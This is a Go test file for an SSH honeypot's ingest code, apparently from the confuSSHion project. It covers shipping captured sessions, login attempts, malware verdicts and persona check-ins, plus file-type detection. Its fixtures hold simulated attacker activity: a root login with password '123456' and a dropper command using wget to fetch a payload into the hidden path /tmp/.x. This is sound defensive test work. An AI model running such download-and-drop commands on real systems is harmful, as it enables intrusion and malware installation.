package ingest

import (
	"compress/gzip"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/store"
)

func TestUploadedEventsPrioritizeClientEvidenceOverServerOutput(t *testing.T) {
	var events []store.Event
	largeReply := strings.Repeat("x", MaxEventOutputBytes)
	for range MaxSessionOutputBytes / MaxEventOutputBytes {
		events = append(events, store.Event{Kind: "cmd", Input: "echo input", Output: largeReply})
	}
	requests := []store.Event{
		{Kind: "sql", Input: "BEGIN", Output: "BEGIN;\n-- BEGIN\nSELECT 1;\n-- SELECT 1\n"},
		{Kind: "http", Input: "POST /", Output: "POST / HTTP/1.1\n\nrequest body"},
		{Kind: "http-submission", Output: "submitted command"},
		{Kind: "http-upload", Output: "filename=upload.txt"},
		{Kind: "styx", Output: "Tattach tag 1\nRattach tag 1"},
	}
	firstRequest := len(events)
	events = append(events, requests...)
	got := uploadedEvents(events)
	var outputBytes int
	for i, ev := range got {
		outputBytes += len(ev.Output)
		if ev.Kind != events[i].Kind || ev.Input != events[i].Input {
			t.Fatalf("event %d was changed or reordered", i)
		}
		if i >= firstRequest && ev.Output != events[i].Output {
			t.Errorf("event %d (%s) lost captured client evidence", i, ev.Kind)
		}
	}
	if outputBytes > MaxSessionOutputBytes {
		t.Errorf("output exceeds session budget: %d bytes", outputBytes)
	}
}

func seedShipperTestSession(t *testing.T, ctx context.Context, st *store.Store) []byte {
	t.Helper()
	now := time.Now().UTC().Truncate(time.Second)
	sess := &store.Session{
		SID:           "sess-1",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:54321",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.1:22",
		StartTime:     now,
		EndTime:       now.Add(4 * time.Second),
		RXBytes:       128,
		TXBytes:       512,
	}
	if err := st.SaveSession(ctx, sess); err != nil {
		t.Fatalf("save session: %v", err)
	}
	if err := st.LinkSessionConnection(ctx, "sess-1", "conn-1"); err != nil {
		t.Fatalf("link conn: %v", err)
	}
	if err := st.AppendEvent(ctx, &store.Event{
		SID:      "sess-1",
		TS:       now.Add(time.Second),
		Kind:     "cmd",
		Input:    "apt-get update",
		Output:   "-bash: apt-get: command not found\n",
		ExitCode: 127,
	}); err != nil {
		t.Fatalf("append event: %v", err)
	}
	for _, att := range []*store.AuthAttempt{
		{TS: now, SID: "conn-1", RemoteIP: "203.0.113.42", User: "root", Method: "password", Secret: "wrongpass", ClientVersion: "SSH-2.0-libssh2_1.8.0"},
		{TS: now.Add(time.Second), SID: "conn-1", RemoteIP: "203.0.113.42", User: "root", Method: "password", Secret: "123456", ClientVersion: "SSH-2.0-libssh2_1.8.0", Accepted: true},
	} {
		if err := st.RecordAuth(ctx, att); err != nil {
			t.Fatalf("record auth: %v", err)
		}
	}
	if err := st.RecordSSHRequest(ctx, "conn-1", "pty-req", "term=xterm", []byte{1, 2, 3}, true); err != nil {
		t.Fatalf("record ssh req: %v", err)
	}
	digest, _, err := st.PutBlob(ctx, []byte("this is definitely a fake malware sample payload > 32 bytes"), now)
	if err != nil {
		t.Fatalf("put blob: %v", err)
	}
	if err := st.RecordSampleRef(ctx, &store.SampleRef{
		SHA256:  digest,
		SID:     "sess-1",
		TS:      now.Add(2 * time.Second),
		Op:      "write",
		Path:    "/tmp/.x",
		Command: "wget http://example.invalid/x -O /tmp/.x",
	}); err != nil {
		t.Fatalf("record sample ref: %v", err)
	}
	return digest
}

func TestShipperSyncsSessionsAuthAndVerdicts(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	digest := seedShipperTestSession(t, ctx, st)

	var (
		mu       sync.Mutex
		sessions []SessionBundle
		batches  []AuthBatch
		verdicts []VerdictUpdate
	)

	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if got := r.Header.Get("Authorization"); got != "Bearer secret-tok" {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		if r.Header.Get("Content-Encoding") != "gzip" {
			http.Error(w, "expected gzip", http.StatusBadRequest)
			return
		}
		gzr, err := gzip.NewReader(r.Body)
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		defer func() {
			if err := gzr.Close(); err != nil {
				t.Errorf("close gzip: %v", err)
			}
		}()

		mu.Lock()
		defer mu.Unlock()
		switch r.URL.Path {
		case "/api/v1/ingest/session":
			var b SessionBundle
			if err := json.NewDecoder(gzr).Decode(&b); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			sessions = append(sessions, b)
		case "/api/v1/ingest/auth":
			var b AuthBatch
			if err := json.NewDecoder(gzr).Decode(&b); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			batches = append(batches, b)
		case "/api/v1/ingest/verdict":
			var v VerdictUpdate
			if err := json.NewDecoder(gzr).Decode(&v); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			verdicts = append(verdicts, v)
		case "/api/v1/ingest/checkin":
			// Covered by TestShipperCheckinsAndRotation.
		default:
			http.NotFound(w, r)
			return
		}
		w.WriteHeader(http.StatusAccepted)
	})

	client := NewClient("http://master.test", "secret-tok")
	client.HTTP = &http.Client{Transport: handlerTransport{h: handler}}
	client.BaseBackoff = time.Millisecond
	shipper := NewShipper(st, client, "sensor-a", "sparky-t4", "Oracle Solaris 11.2", "sparc64")
	shipper.SendVerdictAsync(digest, `{"status":"analyzed","severity":"hostile"}`)
	shipper.SyncOnce(ctx)
	// Second sync should be a no-op because session + auth cursor + checkin are already synced.
	shipper.SyncOnce(ctx)

	mu.Lock()
	defer mu.Unlock()
	if len(sessions) != 1 {
		t.Fatalf("expected 1 session upload, got %d", len(sessions))
	}
	got := sessions[0]
	if got.SID != "sess-1" || got.Sensor != "sensor-a" || len(got.Events) != 1 || len(got.AuthAttempts) != 2 || len(got.SSHRequests) != 1 || len(got.Samples) != 1 {
		t.Fatalf("unexpected session bundle: %+v", got)
	}
	if got.Samples[0].FileType == "" {
		t.Fatalf("expected detected FileType on uploaded sample, got empty")
	}
	if len(batches) != 1 || len(batches[0].Attempts) != 2 {
		t.Fatalf("expected 1 auth batch with 2 attempts, got %+v", batches)
	}
	if len(verdicts) != 1 || verdicts[0].Verdict == "" {
		t.Fatalf("expected 1 verdict update, got %+v", verdicts)
	}
}

func TestShipperCheckinsAndRotation(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	var (
		mu       sync.Mutex
		checkins []Checkin
	)
	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/api/v1/ingest/checkin" {
			w.WriteHeader(http.StatusAccepted)
			return
		}
		gzr, err := gzip.NewReader(r.Body)
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		defer func() {
			if err := gzr.Close(); err != nil {
				t.Errorf("close gzip: %v", err)
			}
		}()
		var c Checkin
		if err := json.NewDecoder(gzr).Decode(&c); err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		mu.Lock()
		checkins = append(checkins, c)
		mu.Unlock()
		w.WriteHeader(http.StatusAccepted)
	})

	client := NewClient("http://master.test", "secret-tok")
	client.HTTP = &http.Client{Transport: handlerTransport{h: handler}}
	client.BaseBackoff = time.Millisecond
	shipper := NewShipper(st, client, "sensor-a", "sparky-t4", "Oracle Solaris 11.2", "sparc64")
	shipper.SetEndpoints("203.0.113.10", 22, 0)
	shipper.SetPersona("solaris11", "sparky-t4", "Oracle Solaris 11.2", "sparc64", 0)
	shipper.SyncOnce(ctx)
	shipper.SyncOnce(ctx)
	shipper.SetPersona("ultrix", "ds5000-01", "DEC ULTRIX V4.5", "mips", 23)
	shipper.SyncOnce(ctx)

	mu.Lock()
	defer mu.Unlock()
	if len(checkins) != 2 {
		t.Fatalf("expected 2 checkins (startup + rotation), got %d: %+v", len(checkins), checkins)
	}
	if checkins[0].Env != "solaris11" || checkins[0].SSHPort != 22 || checkins[0].TelnetPort != 0 || checkins[0].PublicHost != "203.0.113.10" {
		t.Errorf("unexpected initial checkin: %+v", checkins[0])
	}
	if checkins[1].Env != "ultrix" || checkins[1].Hostname != "ds5000-01" || checkins[1].SSHPort != 22 || checkins[1].TelnetPort != 23 {
		t.Errorf("unexpected rotated checkin: %+v", checkins[1])
	}
}

func TestDetectFileType(t *testing.T) {
	// Minimal 20-byte ELF header helper: class (1=32,2=64), data (1=LE,2=BE), type, machine.
	elfHdr := func(class, endian byte, eType, eMachine uint16) []byte {
		b := make([]byte, 24)
		copy(b, "\x7fELF")
		b[4] = class
		b[5] = endian
		if endian == 1 {
			b[16], b[17] = byte(eType), byte(eType>>8)
			b[18], b[19] = byte(eMachine), byte(eMachine>>8)
		} else {
			b[16], b[17] = byte(eType>>8), byte(eType)
			b[18], b[19] = byte(eMachine>>8), byte(eMachine)
		}
		return b
	}

	cases := []struct {
		name     string
		filename string
		data     []byte
		want     string
	}{
		{"elf x86_64", "/tmp/.x", elfHdr(2, 1, 2, 62), "ELF 64-bit x86_64"},
		{"elf sparc64", "/tmp/bin", elfHdr(2, 2, 2, 43), "ELF 64-bit SPARC"},
		{"elf riscv64", "/tmp/rv", elfHdr(2, 1, 3, 243), "ELF 64-bit RISC-V"},
		{"elf mipsel", "/tmp/bot.mipsel", elfHdr(1, 1, 2, 8), "ELF 32-bit MIPSEL"},
		{"elf mips be", "/tmp/bot.mips", elfHdr(1, 2, 2, 8), "ELF 32-bit MIPS"},
		{"elf vax", "/tmp/vaxbin", elfHdr(1, 1, 2, 75), "ELF 32-bit VAX"},
		{"elf sh4", "/tmp/bot.sh4", elfHdr(1, 1, 2, 42), "ELF 32-bit SuperH"},
		{"elf ppc64le", "/tmp/ppc", elfHdr(2, 1, 2, 21), "ELF 64-bit PowerPC64LE"},
		{"elf s390x", "/tmp/s390x", elfHdr(2, 2, 2, 22), "ELF 64-bit s390x"},
		{"elf arc", "/tmp/arc", elfHdr(1, 1, 2, 93), "ELF 32-bit ARC"},
		{"elf loongarch", "/tmp/la", elfHdr(2, 1, 2, 258), "ELF 64-bit LoongArch"},
		{"gzip", "/tmp/drop.tar.gz", []byte{0x1f, 0x8b, 0x08, 0x00}, "gzip compressed data"},
		{"bash script", "/tmp/run.sh", []byte("#!/bin/bash\nwget http://x/y\n"), "Bash script"},
		{"html 404", "/tmp/miner", []byte("<!DOCTYPE html><html><title>404 Not Found</title></html>"), "HTML document"},
		{"ssh pubkey", "authorized_keys", []byte("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI test@host\n"), "SSH public key"},
		{"empty", "/tmp/empty", nil, "empty"},
	}

	for _, tc := range cases {
		if got := DetectFileType(tc.filename, tc.data); got != tc.want {
			t.Errorf("%s: DetectFileType = %q, want %q", tc.name, got, tc.want)
		}
	}
}

type handlerTransport struct {
	h http.Handler
}

func (ht handlerTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	rec := httptest.NewRecorder()
	ht.h.ServeHTTP(rec, req)
	return rec.Result(), nil
}
